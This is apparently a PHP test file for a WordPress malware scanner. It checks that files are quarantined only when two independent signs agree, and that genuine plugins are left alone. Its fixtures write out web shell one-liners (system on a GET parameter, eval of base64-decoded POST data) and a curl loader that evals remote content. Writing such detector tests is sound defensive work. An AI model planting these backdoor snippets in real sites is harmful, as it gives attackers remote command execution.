<?php
/**
 * Confirmed malware acts; genuine files with one alarming trait do not (SERV-86).
 *
 * A run over all sites (1,817,279 files) reported, and left live, files
 * confirmed as malware by hand that day, while the same rules also reported
 * genuine plugins (ManageWP worker, Backuply, Loginizer, NuSOAP and others).
 * For request_to_exec_oneliner, php_in_uploads, eval_in_repeated_dir and the
 * new eval_in_twin_dir (x/x), remote_code_loader, packed_code_review,
 * eval_decoded_payload, shell_self_tail_decompress and wp_root_typosquat a
 * finding now acts only with two independent signs, one of them about what
 * the code does; one sign is reported and left. Decided in
 * Scanner::applyThreatPolicy(), which the monitor reaches through
 * apply-policy, so every engine gives the same answer. Inert fixtures only:
 * the command names and payloads are never run.
 */

require_once __DIR__ . '/assert.php';
$ctx = require __DIR__ . '/bootstrap.php';
$sb = str_replace('\\', '/', $ctx['sandbox']);
$W = "$sb/home/acct/public_html";
$b64 = base64_encode('echo "inert";');

$act = [
    'chr() one-liner at the root'      => ["$W/cmd.php", "<?php system(\$_GET[chr(99).chr(109).chr(100)]);\n"],
    'chr() one-liner in mu-plugins'    => ["$W/wp-content/mu-plugins/a.php", "<?php system(\$_GET[chr(99).chr(109).chr(100)]);\n"],
    'uploads loader with eval'         => ["$W/wp-content/uploads/2026/12/x.php", "<?php eval(base64_decode(\$_POST['x']));\n"],
    'uploads include of a hidden name' => ["$W/wp-content/uploads/2026/12/y.php", "<?php include(base64_decode('" . base64_encode('pic.tif') . "'));\n"],
    'x/x folder with eval'             => ["$W/images/images/z.php", "<?php eval(base64_decode('$b64'));\n"],
    'curl loader'                      => ["$W/load.php", "<?php \$c=curl_init('http://example.invalid/p.txt'); curl_setopt(\$c,CURLOPT_RETURNTRANSFER,1); eval('?>'.curl_exec(\$c));\n"],
    'one-liner in a genuine product\'s folder' => ["$W/wp-content/plugins/worker/x.php", "<?php /*\nPlugin Name: ManageWP - Worker\n*/ system(\$_GET[chr(99).chr(109).chr(100)]);\n"],
];
$keep = [
    'command call behind a capability check' => ["$W/wp-content/plugins/tool/run.php",
        "<?php\nfunction tool_run() {\n if (!current_user_can('manage_options')) { return; }\n system(\$_POST['cmd']);\n}\n"],
    'a library repeating a folder, no request, no decode' => ["$W/wp-content/plugins/lib/src/src/a.php",
        "<?php\nclass A { public function run(\$x) { return strlen(\$x); } }\n"],
    'a remote fetch that is only displayed' => ["$W/wp-content/plugins/feed/feed.php",
        "<?php\nfunction feed_get() { return wp_remote_retrieve_body(wp_remote_get('https://example.invalid/feed')); }\n"],
];
// The act stand-ins reach disk only inside Docker (Defender, 18 Dec 2026).
$hostileSkip = t_hostile_skip('the scan moving the two-sign files');
foreach (($hostileSkip ? [] : $act) + $keep as [$f, $c]) { @mkdir(dirname($f), 0755, true); file_put_contents($f, $c); }

foreach ($act as $what => [$f, $c]) {
    $d = TwoSigns::decide($f, $c);
    t_ok($d['act'], "$what: two signs, at least one about what it does, act (" . implode('', array_keys($d['signs'])) . ')');
    t_ok(count($d['signs']) >= 2, "$what: the finding lists its signs");
}
foreach ($keep as $what => [$f, $c]) {
    t_ok(!TwoSigns::decide($f, $c)['act'], "$what: not acted on");
}
// One sign only, from each act fixture's strongest trait.
t_ok(!TwoSigns::decide("$W/wp-content/plugins/x/big.php", "<?php\nfunction a(){}\nfunction b(){}\nclass K {}\n\$k = 'x';\neval(\$k);\n")['act'],
     'eval of a variable in an ordinary plugin file: at most one sign, reported');
t_ok(!TwoSigns::decide("$W/wp-content/uploads/2026/12/i.php", "<?php echo 'index';\n")['act'],
     'a place alone (uploads) is one sign: reported');
t_eq([], array_intersect_key(TwoSigns::signs("$W/a.php", "<?php\n/* system(\$_GET['c']); eval(base64_decode('x')); */\necho 1;\n"), ['A' => 1, 'B' => 1]),
     'a comment runs nothing: no sign from a docblock');

// The scan: auto-quarantine on, high = delete. What acts is quarantined with a copy, never deleted.
Database::setSetting('auto_quarantine', '1');
Database::setSetting('policy_high_action', 'delete');
$j = (int) Database::insert('scan_jobs', ['scan_type' => 'full', 'status' => 'running', 'started_at' => time(), 'scan_path' => $W, 'requested_by' => '@cli']);
(new Scanner())->runPatternScan($W, $j); clearstatcache();
$rows = [];
foreach (Database::fetchAll('SELECT file_path, threat_name, status, action_taken, detail FROM threats WHERE scan_job_id=?', [$j]) as $r) { $rows[$r['file_path']] = $r; }
foreach ($hostileSkip ? [] : $act as $what => [$f, $c]) {
    $r = $rows[$f] ?? null;
    t_ok($r !== null && !is_file($f), "$what: found and moved by the scan (" . ($r['threat_name'] ?? 'not found') . ')');
    t_ok($r === null || $r['status'] !== 'deleted', "$what: kept as a recoverable copy, never deleted");
}
foreach ($keep as $what => [$f, $c]) { t_ok(is_file($f), "$what: left in place by the scan"); }

// The monitor's path: apply-policy on a row named by a SERV-86 rule, one sign only.
$f = "$W/wp-content/uploads/2026/12/plain.php"; @mkdir(dirname($f), 0755, true); file_put_contents($f, "<?php echo 'index';\n");
$id = (int) ThreatStore::record(['file_path' => $f, 'threat_name' => 'SG.WP.php_in_uploads', 'threat_type' => 'backdoor',
    'severity' => 'high', 'hash' => hash_file('sha256', $f), 'size' => filesize($f), 'status' => 'active', 'detail' => 'monitor']);
$r = (new Scanner())->applyThreatPolicy($f, $id, 'high', 'SG.WP.php_in_uploads');
t_ok(!empty($r['report_only']) && is_file($f), 'the monitor\'s finding with one sign is reported and left, as in the scan');
$mon = (string) file_get_contents($ctx['repo'] . '/backend/daemon/monitor.py');
t_ok(strpos($mon, "if rr in TWO_SIGN_RULES and not (full or address or genuine):") !== false, 'the monitor hands these rules to apply-policy instead of deciding alone');
